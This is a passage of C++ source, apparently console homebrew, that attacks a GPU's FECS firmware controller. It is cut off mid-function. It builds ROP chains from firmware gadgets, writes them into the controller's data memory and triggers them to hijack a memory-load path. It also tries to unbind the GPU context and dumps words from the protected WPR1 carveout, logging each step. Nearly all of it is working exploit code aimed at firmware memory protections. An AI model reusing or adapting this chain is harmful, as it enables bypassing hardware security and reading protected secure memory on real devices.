// A3C=0x40, then the MEM_TARGET=1 helper mode.  Mode word 1 (bit31 override,
// the stock 0x67 path) is never used: that is the WPR1 freeze.
constexpr LoadVariant kLoadVariants[] = {
    { 0u, 0xc0u, "mode0 MEM_TARGET=0 A3C=0xc0" },
    { 0u, 0x40u, "mode0 MEM_TARGET=0 A3C=0x40" },
    { 2u, 0xc0u, "mode2 MEM_TARGET=1 A3C=0xc0" },
};

struct LoadOutcome {
    bool ran = false;
    bool completed = false; // MAILBOX1 changed and liveness ping passed
    bool hung = false;
    bool faulted = false;   // HOST_INT_STATUS bit16 after the chain
    u32 value = 0;
    u32 report = 0;         // MAILBOX6 seen at the 0x7383 handshake (0 = none)
    u32 acks = 0;
};

LoadOutcome runLoadChain(const Port& port, AppendFn append, u32 pa, const LoadVariant& v,
                         u32 mailbox6_old) {
    LoadOutcome out = {};
    char line[384];
    const MemifVals old = {
        port.readRaw(kFecsMemBase), port.readRaw(kFecsMemA38), port.readRaw(kFecsMemA3c),
    };
    const RopWord words[] = {
        { kTopPivotDelta, kPivotDelta1, "top pivot delta D[0x27d4]" },
        { kTopPivotPc, kStubAddSpR0Ret, "top pivot gadget D[0x27d8]" },
        { kRopEntry, kStubMpopRetR4, "ROP entry 0x602 (mpopret r4)" },
        { kFrame1R4, 0u, "frame1 r4" }, { kFrame1R3, 0u, "frame1 r3" },
        { kFrame1R2, 0u, "frame1 r2" }, { kFrame1R1, kTopReturnSlot, "frame1 r1=D[0x27d0]" },
        { kFrame1R0, kStubMainLoop + 1u, "frame1 r0=0x7ec0" },
        { kFrame1Pc, kStubStoreMinus1, "frame1 pc 0xab7" },
        { kFrame2R4, 0u, "frame2 r4" }, { kFrame2R3, 0u, "frame2 r3" },
        { kFrame2R2, 0u, "frame2 r2" }, { kFrame2R1, kFinalR0Slot, "frame2 r1=D[0x27cc]" },
        { kFrame2R0, kMainR0 + 1u, "frame2 r0=0xcad" },
        { kFrame2Pc, kStubStoreMinus1, "frame2 pc 0xab7" },
        { kFrame3R4, 0u, "frame3 r4" }, { kFrame3R3, 0u, "frame3 r3" },
        { kFrame3R2, 0u, "frame3 r2" }, { kFrame3R1, kFinalPcSlot, "frame3 r1=D[0x27c8]" },
        { kFrame3R0, kStubMpopRetR0 + 1u, "frame3 r0=0x8c" },
        { kFrame3Pc, kStubStoreMinus1, "frame3 pc 0xab7" },
        { kFrame4R4, 0u, "frame4 r4" }, { kFrame4R3, 0u, "frame4 r3" },
        { kFrame4R2, v.a3c, "frame4 r2=target A3C" },
        { kFrame4R1, kTargetMemA38, "frame4 r1=target A38=0" },
        { kFrame4R0, pa >> 8, "frame4 r0=target MEM_BASE" },
        { kFrame4Pc, kStubMemifWriteTail, "frame4 pc 0x654" },
        { kLFrame5 + 0x00u, 0u, "frame5L r2" }, { kLFrame5 + 0x04u, 0u, "frame5L r1" },
        { kLFrame5 + 0x08u, 0u, "frame5L r0" },
        { kLFrame5Pc, kStubMpopRetR4, "frame5L pc 0x602" },
        { kLFrame6 + 0x00u, 0u, "frame6L r4=0 (r14 select)" },
        { kLFrame6 + 0x04u, old.base, "frame6L r3=old MEM_BASE" },
        { kLFrame6 + 0x08u, old.a38, "frame6L r2=old A38" },
        { kLFrame6 + 0x0cu, old.a3c, "frame6L r1=old A3C" },
        { kLFrame6 + 0x10u, pa, "frame6L r0=target low32" },
        { kLFrame6Pc, kStub67HandlerTail, "frame6L pc 0x36f8" },
        { kLStack + 0x00u, v.mode_word, "S mode word" },
        { kLStack + 0x04u, 1u, "S load flag" },
        { kLStack + 0x08u, 2u, "S wait flag" },
        { kLEpi + 0x00u, kMainR4, "epi r4=main" }, { kLEpi + 0x04u, kMainR3, "epi r3=main" },
        { kLEpi + 0x08u, kMainR2, "epi r2=main" }, { kLEpi + 0x0cu, kMainR1, "epi r1=main" },
        { kLEpi + 0x10u, kLPivotDelta, "epi r0=pivot delta" },
        { kLEpiPc, kStubAddSpR0Ret, "epi pc 0x283" },
    };
    if (!writeRopWords(port, append, words, sizeof(words) / sizeof(words[0]), false)) {
        out.hung = true;
        append("  load chain: ROP stack write failed — reboot required\n");
        return out;
    }
    if (port.readRaw(kFecsHostIntStatus) != 0u) {
        append("  load chain: HOST_INT_STATUS nonzero before trigger; skipped\n");
        return out;
    }
    port.write(kFecsMailbox1, kMailboxSentinel, "MAILBOX1 sentinel before load chain");
    out.ran = true;
    if (!writeDmemVia2f(port, kTopReturnSlot, kStubMpopRetR0, append,
                        "load chain trigger D[0x27d0]=0x8b", true)) {
        out.hung = true;
        append("  load chain: trigger method did not complete — reboot required\n");
        return out;
    }

    // MAILBOX1 changes when the handler tail sends D[0x900].  Mode 0 first
    // blocks in 0x7383 until the host clears HOST_INT_STATUS bit0.
    bool seen = false;
    u32 tries = 0;
    for (tries = 1; tries <= kPollTries * 3u && !seen; tries++) {
        const u32 st = port.readRaw(kFecsHostIntStatus);
        if ((st & 1u) != 0u && out.acks < 4u) {
            out.report = port.readRaw(kFecsMailbox6);
            port.write(kFecsHostIntClear, 1u, "HOST_INT_CLEAR bit0 (0x7383 handshake ack)");
            out.acks++;
            continue;
        }
        const u32 mb1 = port.readRaw(kFecsMailbox1);
        if (mb1 != kMailboxSentinel) {
            out.value = mb1;
            seen = true;
            break;
        }
        svcSleepThread(1000000ULL);
    }
    if (out.report != 0u && out.report != mailbox6_old) {
        port.write(kFecsMailbox6, mailbox6_old, "MAILBOX6 restore after 0x7383 report");
    }
    if (!seen) {
        out.hung = true;
        std::snprintf(line, sizeof(line),
                      "  load chain (%s) pa=0x%08x: MAILBOX1 never changed (acks=%u mb6=0x%08x) — "
                      "FECS stuck in xdld/xdwait, reboot required\n",
                      v.name, pa, out.acks, out.report);
        append(line);
        port.read(kFecsCpuctl, "FECS CPUCTL after load-chain timeout");
        port.read(kFecsTracePc, "FECS TRACEPC after load-chain timeout");
        port.read(kFecsXferStatus, "FECS XFER_STATUS after load-chain timeout");
        port.read(kFecsMemTarget, "FECS MEM_TARGET after load-chain timeout");
        logGpuMmuPgraphSnapshot(port, "load-chain timeout", append);
        return out;
    }
    svcSleepThread(10000000ULL); // let the tail restore MEMIF and pivot home
    if (!pingQueue(port, append, "post-load-chain liveness")) {
        out.hung = true;
        append("  load chain: liveness ping failed; main loop not restored — reboot required\n");
        port.read(kFecsTracePc, "FECS TRACEPC after load-chain ping timeout");
        return out;
    }
    const u32 st_after = port.readRaw(kFecsHostIntStatus);
    out.faulted = (st_after & 0x00010000u) != 0u;
    out.completed = true;
    const MemifVals now = {
        port.readRaw(kFecsMemBase), port.readRaw(kFecsMemA38), port.readRaw(kFecsMemA3c),
    };
    const u32 mem_target = port.readRaw(kFecsMemTarget);
    std::snprintf(line, sizeof(line),
                  "  load chain (%s) pa=0x%08x: value=0x%08x acks=%u mb6=0x%08x host_int=0x%08x%s "
                  "memif_restored=%s mem_target=0x%08x\n",
                  v.name, pa, out.value, out.acks, out.report, st_after,
                  out.faulted ? " (bit16 FAULT)" : "",
                  (now.base == old.base && now.a38 == old.a38 && now.a3c == old.a3c) ? "OK" : "NO",
                  mem_target);
    append(line);
    if (out.faulted) {
        port.read(kPfbMmuFaultStatus, "PFB MMU_FAULT_STATUS after load chain");
        port.read(kPfbMmuFaultAddrLo, "PFB MMU_FAULT_100e4c after load chain");
    }
    return out;
}

struct HijackResult {
    bool context_free = false;
    bool control_ok = false;
    int variant = -1;
    bool wpr_ran = false;
    u32 wpr_words = 0;
    bool hung = false;
};

// Seeds D[0x900] with a known word via a stock 0x67 read so a silent no-op
// load is distinguishable from a real transfer (method 0x2f cannot reach
// D[0x900]: its index base is 0xe48).
bool seedScratch(const Port& port, AppendFn append, u32 pa, u32* seed) {
    const ExtReadResult r = readTargetWord(port, pa, 3u << 30, append, "seed D[0x900]");
    *seed = r.result;
    return r.seen && r.status == 1u;
}

HijackResult runLoadHijack(const Port& port, AppendFn append, u32 load_mode,
                           u32 mailbox6_old) {
    HijackResult h = {};
    char line[320];
    const u32 cur = port.readRaw(kFecsCurrentCtx);
    const u32 arb = port.readRaw(kFecsMemArbPtr);
    h.context_free = (cur == 0u && arb == 0u);
    std::snprintf(line, sizeof(line),
                  "  [load hijack mode %u] CURRENT_CTX=0x%08x ARB_CTX_PTR=0x%08x %s\n",
                  load_mode, cur, arb,
                  h.context_free ? "no context (boot-load state)" : "BOUND — skipped, run again");
    append(line);
    if (!h.context_free) {
        return h;
    }

    // Control: the carveout word every method 0x67 run reads as 0xe17cb072.
    const ExtReadResult ref = readTargetWord(port, static_cast<u32>(kExternalTestAddr),
                                             3u << 30, append, "control reference (bit31 path)");
    if (!ref.seen) {
        h.hung = true;
        return h;
    }
    if (ref.status != 1u || ref.result != kExternalTestExpected) {
        append("  control reference read did not return 0xe17cb072; hijack skipped\n");
        return h;
    }
    for (u32 i = 0; i < sizeof(kLoadVariants) / sizeof(kLoadVariants[0]); i++) {
        const LoadVariant& v = kLoadVariants[i];
        u32 seed = 0;
        if (!seedScratch(port, append, static_cast<u32>(kExternalTestAddr) - 4u, &seed) ||
            seed == kExternalTestExpected || seed == kMailboxSentinel) {
            append("  seed read failed or collides with the control word; variant skipped\n");
            continue;
        }
        const LoadOutcome o = runLoadChain(port, append,
                                           static_cast<u32>(kExternalTestAddr), v, mailbox6_old);
        if (o.hung) {
            h.hung = true;
            return h;
        }
        const char* verdict = !o.completed ? "NOT RUN"
            : (o.value == kExternalTestExpected ? "MATCH (MEM_TARGET!=bit31 load works)"
            : (o.value == seed ? "NO TRANSFER (seed unchanged)" : "OTHER VALUE"));
        std::snprintf(line, sizeof(line),
                      "  control %s: got=0x%08x want=0x%08x seed=0x%08x %s\n",
                      v.name, o.value, kExternalTestExpected, seed, verdict);
        append(line);
        if (o.completed && o.value == kExternalTestExpected && !o.faulted && h.variant < 0) {
            h.variant = static_cast<int>(i);
            h.control_ok = true;
            if (load_mode == 30u) {
                break; // WPR run: one proven variant is enough
            }
        }
        if (o.faulted) {
            append("  bit16 fault latched; stopping variants\n");
            break;
        }
    }
    if (load_mode != 30u) {
        return h;
    }
    if (!h.control_ok) {
        append("  WPR1 read NOT attempted: no non-bit31 variant read the carveout control word\n");
        return h;
    }

    const LoadVariant& v = kLoadVariants[h.variant];
    std::snprintf(line, sizeof(line),
                  "  WPR1 dump: %u words from PA 0x%08x via %s\n",
                  kWprDumpWords, kWprDumpBase, v.name);
    append(line);
    h.wpr_ran = true;
    for (u32 w = 0; w < kWprDumpWords; w++) {
        const u32 pa = kWprDumpBase + w * 4u;
        if (pa < kWpr1Lo || pa >= kWpr1Hi) {
            break;
        }
        u32 seed = 0;
        if (!seedScratch(port, append, static_cast<u32>(kExternalTestAddr), &seed)) {
            append("  seed read failed; WPR1 dump stopped\n");
            break;
        }
        const LoadOutcome o = runLoadChain(port, append, pa, v, mailbox6_old);
        if (o.hung) {
            h.hung = true;
            break;
        }
        std::snprintf(line, sizeof(line), "  WPR1 0x%08x = 0x%08x%s%s\n", pa, o.value,
                      o.value == seed ? " (== seed: no transfer)" : "",
                      o.faulted ? " (bit16 fault)" : "");
        append(line);
        h.wpr_words++;
        if (o.faulted) {
            break;
        }
    }
    return h;
}

} // namespace

void probeFecsExternalWriteMethod(u64 va_bar0, u64 custom_pa, u32 custom_expected,
                                  bool try_unbind, AppendFn append, u32 load_mode) {
    char line[2048];
    append("\n[FECS Controlled Physical XDST via Method 0x67 + ROP (modes 12-15, BAR0 0x409000)]\n");
    if (va_bar0 == 0) {
        append("  skipped: BAR0 unmapped\n  FECS RESULT: NOT OK (BAR0 unmapped)\n");
        return;
    }

    // v9: mode 13 runs the store at the KHNV1 donor-pinned CPU DRAM page
    // (custom_pa); mode 12 keeps the fixed carveout tail; mode 14 = custom PA
    // with in-FECS verification (Window #2: reads work there, so the
    // marker/restore cycle is verifiable without the donor); mode 15 = try
    // the NEW_CTX=0 unbind (host write + method 0x10000) first, then the
    // carveout store.  The 40-bit PA must be 256-byte aligned for the
    // MEM_BASE<<8 addressing model.
    u64 target_pa = kTargetLow32;
    u32 pin_expected = 0;
    bool donor_mode = false;
    if (custom_pa != 0) {
        if ((custom_pa >> 40) != 0 || (custom_pa & 0xffu) != 0) {
            std::snprintf(line, sizeof(line),
                          "  custom_pa=0x%016llx rejected (40-bit, 256B-aligned required); "
                          "falling back to carveout tail\n",
                          static_cast<unsigned long long>(custom_pa));
            append(line);
        } else {
            target_pa = custom_pa;
            pin_expected = custom_expected;
            donor_mode = (custom_expected != 0u); // 0 = in-FECS verification (mode 14)
        }
    }
    const u32 target_low32 = static_cast<u32>(target_pa & 0xffffffffu);
    const u32 target_mem_base =
        static_cast<u32>((target_pa >> 8) & 0xffffffffu);
    const u32 target_arg =
        (3u << 30) | static_cast<u32>((target_pa >> 32) & 0xffu);
    const u32 mem_target_host = kTargetSel3MemTarget;
    std::snprintf(line, sizeof(line),
                  "  target selection: pa=0x%010llx donor_mode=%u pin_expected=0x%08x\n",
                  static_cast<unsigned long long>(target_pa), donor_mode ? 1u : 0u,
                  pin_expected);
    append(line);

    MemoryInfo mi = {};
    u32 pi = 0;
    const Result qrc = svcQueryMemory(&mi, &pi, va_bar0);
    const bool readable = R_SUCCEEDED(qrc) && ((mi.perm & Perm_R) != 0);
    const bool writable = readable && ((mi.perm & Perm_Rw) == Perm_Rw);
    std::snprintf(line, sizeof(line),
                  "  mode=%u va=0x%016llx query_rc=0x%08x type=%u perm=0x%x readable=%u writable=%u\n",
                  donor_mode ? 13u : 12u,
                  static_cast<unsigned long long>(va_bar0), qrc,
                  mi.type & 0xffu, mi.perm, readable ? 1u : 0u, writable ? 1u : 0u);
    append(line);
    if (!readable) {
        append("  aborting before register access: BAR0 VA not confirmed readable\n"
               "  FECS RESULT: NOT OK (BAR0 VA not readable)\n");
        return;
    }

    Port port = { reinterpret_cast<volatile u32*>(va_bar0), append };
    const u32 cpuctl = port.read(kFecsCpuctl, "FECS CPUCTL");
    const u32 hwcfg = port.read(kFecsHwcfg, "FECS HWCFG");
    const u32 hwcfg2 = port.read(kFecsHwcfg2, "FECS HWCFG2");
    const u32 fs = port.read(kFecsFs, "FECS FS");
    const u32 sctl = port.read(kFecsSctl, "FECS SCTL");
    const u32 imem_plm = port.read(kFecsImemPlm, "FECS IMEM_PRIV_LEVEL_MASK");
    const u32 dmem_plm = port.read(kFecsDmemPlm, "FECS DMEM_PRIV_LEVEL_MASK");
    const u32 dmactl = port.read(kFecsDmactl, "FECS DMACTL");
    const u32 mem_base_initial = port.read(kFecsMemBase, "FECS MEMIF MEM_BASE initial");
    const u32 mem_a38_initial = port.read(kFecsMemA38, "FECS MEMIF +0xa38 initial");
    const u32 mem_a3c_initial = port.read(kFecsMemA3c, "FECS MEMIF +0xa3c initial");
    port.read(kFecsScratch630, "FECS scratch 0x409630 initial (read-only)");
    port.read(kFecsScratch634, "FECS scratch 0x409634 initial (read-only)");

    // FBIF-class window sweep (read-only).  On GM20x+ falcons the buffer
    // interface config (FBIF_CTL / ALLOW_PHYS_NO_CTX-class bits, MEMACC,
    // TRANCFG) lives in the +0x600..0x630 window; D9 left "FBIF_CTL /
    // ALLOW_PHYS_NO_CTX or usable DMATRFBASE1" as the open question for the
    // host-DMA gate.  Decode offline against nouveau/envytools.
    for (u32 off = 0x409600u; off <= 0x40968cu; off += 4u) {
        if (off == 0x409604u || off == 0x40960cu || off == 0x409614u) {
            continue; // already logged above
        }
        char fbif_label[48];
        std::snprintf(fbif_label, sizeof(fbif_label), "FECS FBIF-window +0x%06x", off);
        port.read(off, fbif_label);
    }
    const u32 mem_target_initial = port.read(kFecsMemTarget, "FECS MEMIF MEM_TARGET initial");
    const u32 arb_ptr = port.read(kFecsMemArbPtr, "FECS MEMIF ARB_CTX_PTR");
    const u32 arb_cmd = port.read(kFecsMemArbCmd, "FECS MEMIF ARB_CTX_CMD");
    const u32 current_ctx = port.read(kFecsCurrentCtx, "FECS CURRENT_CTX");
    const u32 new_ctx = port.read(kFecsNewCtx, "FECS NEW_CTX");
    const u32 ctx_signal = port.read(kFecsCtxSignal, "FECS CTXCTL SIGNAL");
    const u32 hostint_before = port.read(kFecsHostIntStatus, "FECS HOST_INT_STATUS initial");
    const u32 hostint_enable = port.read(kFecsHostIntEnable, "FECS HOST_INT_ENABLE initial");
    const u32 mailbox0_old = port.read(kFecsMailbox0, "FECS MAILBOX0 initial");
    const u32 mailbox1_old = port.read(kFecsMailbox1, "FECS MAILBOX1 initial");
    const u32 mailbox2_old = port.read(kFecsMailbox2, "FECS MAILBOX2 initial");
    const u32 mailbox4_old = port.read(kFecsMailbox4, "FECS MAILBOX4 initial");
    const u32 mailbox6_old = port.read(kFecsMailbox6, "FECS MAILBOX6 initial");
    port.read(kFecsMailbox7, "FECS MAILBOX7 (+0x40981c) initial (stock tail writes 0x2222)");

    logGpuMmuPgraphSnapshot(port, "initial", append);
    u32 pgraph_st = port.readRaw(kPgraphStatus1);
    u32 pgraph_idle_to = port.readRaw(kPgraphFeGoIdleTimeout);
    bool pgraph_awake =
        ((pgraph_st & 0xffff0000u) != 0xbadf0000u) &&
        ((pgraph_idle_to & 0xffff0000u) != 0xbadf0000u);
    if (!pgraph_awake) {
        for (u32 i = 0; i < 200u; i++) {
            svcSleepThread(1000000ULL);
            pgraph_st = port.readRaw(kPgraphStatus1);
            pgraph_idle_to = port.readRaw(kPgraphFeGoIdleTimeout);
            pgraph_awake =
                ((pgraph_st & 0xffff0000u) != 0xbadf0000u) &&
                ((pgraph_idle_to & 0xffff0000u) != 0xbadf0000u);
            if (pgraph_awake)
                break;
        }
        std::snprintf(line, sizeof(line),
                      "  waited for PGRAPH awake (400704/404154): 400704=0x%08x 404154=0x%08x awake=%u\n",
                      pgraph_st, pgraph_idle_to, pgraph_awake ? 1u : 0u);
        append(line);
    }

    const u32 dmem_bytes = ((hwcfg >> 9) & 0x1ffu) << 8;
    const u32 num_gpcs = fs & 0x1fu;
    const bool halted = (cpuctl & (1u << 4)) != 0;
    const bool fs_ok = (num_gpcs >= 1u && num_gpcs <= 3u);
    const bool fatal = (hwcfg == 0xffffffffu || hwcfg == 0);
    const bool geometry_ok = !fatal && dmem_bytes >= 0x2800u;
    const bool basic_ok = !fatal && geometry_ok && fs_ok && !halted && writable;
    bool fecs_sleeping = (cpuctl & (1u << 5)) != 0;
    u32 cpuctl_wait = cpuctl;
    if (basic_ok && !fecs_sleeping) {
        for (u32 i = 0; i < 500u; i++) {
            cpuctl_wait = port.readRaw(kFecsCpuctl);
            if ((cpuctl_wait & (1u << 5)) != 0u) {
                fecs_sleeping = true;
                break;
            }
            svcSleepThread(1000000ULL);
        }
        std::snprintf(line, sizeof(line),
                      "  waited for FECS SLEEPING (CPUCTL bit5): cpuctl=0x%08x sleeping=%u\n",
                      cpuctl_wait, fecs_sleeping ? 1u : 0u);
        append(line);
    }
    const bool memif_idle = ((ctx_signal & (1u << 12)) == 0u) && (mem_target_initial == 0u);
    const bool preflight_ok = basic_ok && fecs_sleeping && memif_idle && pgraph_awake;
    std::snprintf(line, sizeof(line),
                  "  preflight: cpuctl=0x%08x halted=%u hwcfg=0x%08x hwcfg2=0x%08x dmem=0x%x fs=0x%08x gpcs=%u\n"
                  "  sctl=0x%08x imem_plm=0x%08x dmem_plm=0x%08x dmactl=0x%08x pgraph_awake=%u\n"
                  "  memif initial: mem_base=0x%08x a38=0x%08x a3c=0x%08x mem_target=0x%08x "
                  "arb_ptr=0x%08x arb_cmd=0x%08x current=0x%08x new=0x%08x signal=0x%08x\n"
                  "  host_int status=0x%08x enable=0x%08x mailboxes: mb0=0x%08x mb1=0x%08x "
                  "mb2=0x%08x mb4=0x%08x mb6=0x%08x\n"
                  "  target: PA 0x%010llx donor_mode=%u, method 0x67 arg=0x%08x (sel=3), "
                  "MEM_TARGET=0x%08x (host), MEM_BASE frame 0x%08x, A38=0 A3C=0x40\n"
                  "  ROP: base=0x%04x stock_tail=0x%04x (store port2) src=r0 frame, "
                  "trigger=D[0x%04x]=0x%08x -> main loop 0x%08x\n"
                  "  preflight=%s\n",
                  cpuctl, halted ? 1u : 0u, hwcfg, hwcfg2, dmem_bytes, fs, num_gpcs,
                  sctl, imem_plm, dmem_plm, dmactl, pgraph_awake ? 1u : 0u,
                  mem_base_initial, mem_a38_initial, mem_a3c_initial, mem_target_initial,
                  arb_ptr, arb_cmd, current_ctx, new_ctx, ctx_signal,
                  hostint_before, hostint_enable, mailbox0_old, mailbox1_old, mailbox2_old,
                  mailbox4_old, mailbox6_old,
                  static_cast<unsigned long long>(target_pa), donor_mode ? 1u : 0u,
                  target_arg, mem_target_host, target_mem_base,
                  kRopBase, kStubStockStoreTail, kTopReturnSlot,
                  kStubMpopRetR0, kStubMainLoop,
                  preflight_ok ? "OK" : "FAIL");
    append(line);
    if (current_ctx != 0u) {
        std::snprintf(line, sizeof(line),
                      "  WARNING: FECS has a bound context (CURRENT_CTX=0x%08x NEW_CTX=0x%08x "
                      "ARB_CTX_PTR=0x%08x MEM_BASE=0x%08x) — every store attempt in this state "
                      "(v4-v7, tag=9f16) latched fault_during_ctxsw bit16; the one no-context boot "
                      "(all zero + HOST_INT_ENABLE=0x7fffff) stored cleanly end-to-end\n",
                      current_ctx, new_ctx, arb_ptr, mem_base_initial);
        append(line);
    } else {
        std::snprintf(line, sizeof(line),
                      "  NO CONTEXT BOUND (CURRENT_CTX=0, ARB_CTX_PTR=0x%08x, MEM_BASE=0x%08x) — "
                      "the proven-clean store state\n", arb_ptr, mem_base_initial);
        append(line);
    }

    bool enable_written = false;
    bool int_masked = false;
    bool mailbox_touched = false;
    bool mailbox_selftest_ok = false;
    bool liveness_ping_ok = false;
    bool host_int_set_clear_ok = false;
    bool gate_flag_cleared = false;
    bool gate_opened = false;
    bool gate_closed = false;
    bool gate_closed_verified = false;
    bool gate_flag_restored = false;
    bool gate_flag_restore_verified = false;
    bool index_reset_ok = false;
    bool enable_restored = false;
    bool mailbox_restored = false;
    bool status_clean = false;
    bool hung = false;
    bool baseline_read_ok = false;
    u32 baseline_value = 0;
    u32 marker = 0;
    bool rop1_completed = false;
    bool rop1_stack_ok = false;
    bool rop1_trigger_ok = false;
    bool rop1_mailbox_ok = false;
    bool rop1_liveness_ok = false;
    bool rop1_memif_target_ok = false;
    bool readback_marker_ok = false;
    bool readback_marker_timeout = false;
    bool rop2_completed = false;
    bool rop2_stack_ok = false;
    bool rop2_trigger_ok = false;
    bool rop2_mailbox_ok = false;
    bool rop2_liveness_ok = false;
    bool rop2_memif_target_ok = false;
    bool readback_restore_ok = false;
    bool readback_restore_timeout = false;
    bool memif_final_matches_initial = false;
    bool mem_target_restored = false;
    bool unbind_attempted = false;
    bool unbind_ok = true;
    bool arb_settled_ok = true;
    bool deferred_only = false;
    MemifVals old_memif = { mem_base_initial, mem_a38_initial, mem_a3c_initial };
    HijackResult hijack = {};
    u32 anti = 0;

    if (preflight_ok && hostint_before == 0u) {
        enable_written = true;
        port.write(kFecsHostIntEnable, 0u, "HOST_INT_ENABLE mask (0)");
        const u32 en_rb = port.read(kFecsHostIntEnable, "HOST_INT_ENABLE readback");
        int_masked = ((en_rb & kFecsHostEnableWritableMask) == 0u);
        std::snprintf(line, sizeof(line),
                      "  interrupt mask: readback=0x%08x writable_mask=0x%08x %s\n",
                      en_rb, kFecsHostEnableWritableMask, int_masked ? "OK" : "FAIL");
        append(line);
        if (!int_masked) {
            append("  writable interrupt-enable bits did not clear; aborting before method queue\n");
            port.write(kFecsHostIntEnable, hostint_enable, "HOST_INT_ENABLE restore initial");
            enable_restored =
                (port.read(kFecsHostIntEnable, "HOST_INT_ENABLE restore readback") == hostint_enable);
        } else {
            mailbox_touched = true;
            port.write(kFecsMailbox4, target_low32, "MAILBOX4 write self-test");
            const u32 mb4_rb = port.read(kFecsMailbox4, "MAILBOX4 readback self-test");
            port.write(kFecsMailbox1, kMailboxSentinel, "MAILBOX1 write self-test");
            const u32 mb1_rb = port.read(kFecsMailbox1, "MAILBOX1 readback self-test");
            mailbox_selftest_ok = (mb4_rb == target_low32 && mb1_rb == kMailboxSentinel);
            std::snprintf(line, sizeof(line),
                          "  mailbox write self-test: mb4=0x%08x(want 0x%08x) mb1=0x%08x(want 0x%08x) %s\n",
                          mb4_rb, target_low32, mb1_rb, kMailboxSentinel,
                          mailbox_selftest_ok ? "OK" : "FAIL");
            append(line);

            if (mailbox_selftest_ok)
                liveness_ping_ok = pingQueue(port, append, "initial liveness");

            if (mailbox_selftest_ok && liveness_ping_ok) {
                port.write(kFecsHostIntSet, 1u, "HOST_INT_SET bit0 (pre-test)");
                const u32 st_set = port.read(kFecsHostIntStatus, "HOST_INT_STATUS after SET pre-test");
                port.write(kFecsHostIntClear, st_set, "HOST_INT_CLEAR pre-test status");
                const u32 st_clr = port.read(kFecsHostIntStatus, "HOST_INT_STATUS after CLEAR pre-test");
                host_int_set_clear_ok = ((st_set & 1u) != 0u && st_clr == 0u);
                std::snprintf(line, sizeof(line),
                              "  host_int pre-test: set_status=0x%08x clear_readback=0x%08x %s\n",
                              st_set, st_clr, host_int_set_clear_ok ? "OK" : "FAIL");
                append(line);

                if (host_int_set_clear_ok) {
                    gate_flag_cleared = writeDmemVia2f(port, kGateFlagAddr, 0u, append,
                                                       "clear D[0x200] gate flag");
                }
                if (gate_flag_cleared) {
                    port.write(kFecsMailbox0, 0u, "MAILBOX0 clear before method 0x68 enable");
                    port.write(kFecsMethodData, kGateEnableArg, "METHOD_DATA gate key 0xde02");
                    port.write(kFecsMethodPush, kMethodIdGate, "METHOD_PUSH method 0x68 enable");
                    u32 gate_status = 0, gate_tries = 0;
                    const bool gate_seen =
                        pollRegChanged(port, kFecsMailbox0, 0u, &gate_status, &gate_tries);
                    gate_opened = gate_seen && (gate_status == 1u);
                    std::snprintf(line, sizeof(line),
                                  "  gate enable method 0x68 arg=0x%08x: status=0x%08x(tries=%u/%u) %s\n",
                                  kGateEnableArg, gate_status, gate_tries, kPollTries,
                                  gate_opened ? "OK" : "FAIL");
                    append(line);
                }
            }

            if (gate_opened && try_unbind && current_ctx != 0u) {
                unbind_attempted = true;
                std::snprintf(line, sizeof(line),
                              "  mode 15 unbind attempt: CURRENT_CTX=0x%08x NEW_CTX=0x%08x "
                              "ARB_CTX_PTR=0x%08x\n", current_ctx, new_ctx, arb_ptr);
                append(line);
                port.write(kFecsNewCtx, 0u, "NEW_CTX host write 0 (unbind request)");
                const u32 nctx_rb = port.read(kFecsNewCtx, "NEW_CTX readback after write");
                if (nctx_rb != 0u) {
                    std::snprintf(line, sizeof(line),
                                  "  NEW_CTX is not host-writable (readback=0x%08x); "
                                  "unbind aborted — no store attempted\n", nctx_rb);
                    append(line);
                    unbind_ok = false;
                } else {
                    port.write(kFecsMailbox0, 0u, "MAILBOX0 clear for method 0x10000 ctxsw commit");
                    port.write(kFecsMethodData, 0u, "METHOD_DATA arg=0 for method 0x10000");
                    port.write(kFecsMethodPush, kMethodIdCtxCommit,
                               "METHOD_PUSH method 0x10000 ctxsw commit");
                    u32 cmt_status = 0, cmt_tries = 0;
                    const bool cmt_seen =
                        pollRegChanged(port, kFecsMailbox0, 0u, &cmt_status, &cmt_tries);
                    const u32 cur_after = port.read(kFecsCurrentCtx, "FECS CURRENT_CTX after ctxsw commit");
                    const u32 new_after = port.read(kFecsNewCtx, "FECS NEW_CTX after ctxsw commit");
                    const u32 arb_after = port.read(kFecsMemArbPtr, "FECS ARB_CTX_PTR after ctxsw commit");
                    const u32 mb_base_after = port.read(kFecsMemBase, "FECS MEM_BASE after ctxsw commit");
                    const u32 mb6_after = port.read(kFecsMailbox6, "MAILBOX6 after ctxsw commit (0x37/0x39 = handler error)");
                    u32 st_after = port.read(kFecsHostIntStatus, "HOST_INT_STATUS after ctxsw commit");
                    std::snprintf(line, sizeof(line),
                                  "  ctxsw commit: %s status=0x%08x(tries=%u/%u) CURRENT_CTX=0x%08x "
                                  "NEW_CTX=0x%08x ARB_CTX_PTR=0x%08x MEM_BASE=0x%08x MAILBOX6=0x%08x "
                                  "HOST_INT_STATUS=0x%08x\n",
                                  cmt_seen ? "seen" : "TIMEOUT",
                                  cmt_status, cmt_tries, kPollTries, cur_after, new_after,
                                  arb_after, mb_base_after, mb6_after, st_after);
                    append(line);
                    if (st_after != 0u) {
                        port.write(kFecsHostIntClear, st_after, "HOST_INT_CLEAR after ctxsw commit");
                        st_after = port.readRaw(kFecsHostIntStatus);
                    }
                    if (cur_after == 0u) {
                        unbind_ok = true;
                        std::snprintf(line, sizeof(line),
                                      "  UNBOUND via method 0x10000 (CURRENT_CTX=0, ARB_CTX_PTR=0x%08x, "
                                      "MEM_BASE=0x%08x) — the proven-clean store state; nvrm GPU state is "
                                      "now desynced, reboot recommended after this run\n",
                                      arb_after, mb_base_after);
                        append(line);
                    } else {
                        // Fallback hypothesis: the main loop may commit NEW_CTX per
                        // iteration without the 0x10000 method.  Pump pings and re-check.
                        unbind_ok = false;
                        append("  CURRENT_CTX not cleared by method 0x10000; pumping 20x method 0x15 and re-checking (main-loop commit hypothesis)\n");
                        for (u32 i = 0; i < 20u && unbind_ok == false; i++) {
                            if (!pingQueue(port, append, "unbind pump")) {
                                hung = true;
                                unbind_ok = false;
                                append("  liveness ping failed during unbind pump — reboot required\n");
                                break;
                            }
                            const u32 cur_try = port.readRaw(kFecsCurrentCtx);
                            if (cur_try == 0u) {
                                unbind_ok = true;
                                std::snprintf(line, sizeof(line),
                                              "  UNBOUND after %u pings (CURRENT_CTX=0) — main-loop commit confirmed; "
                                              "reboot recommended after this run\n", i + 1u);
                                append(line);
                            }
                        }
                        if (!unbind_ok && !hung) {
                            // Late-clear check: the commit can land right after the
                            // last pump check (the tag=39e4 run cleared between the
                            // 10th ping and the final read).
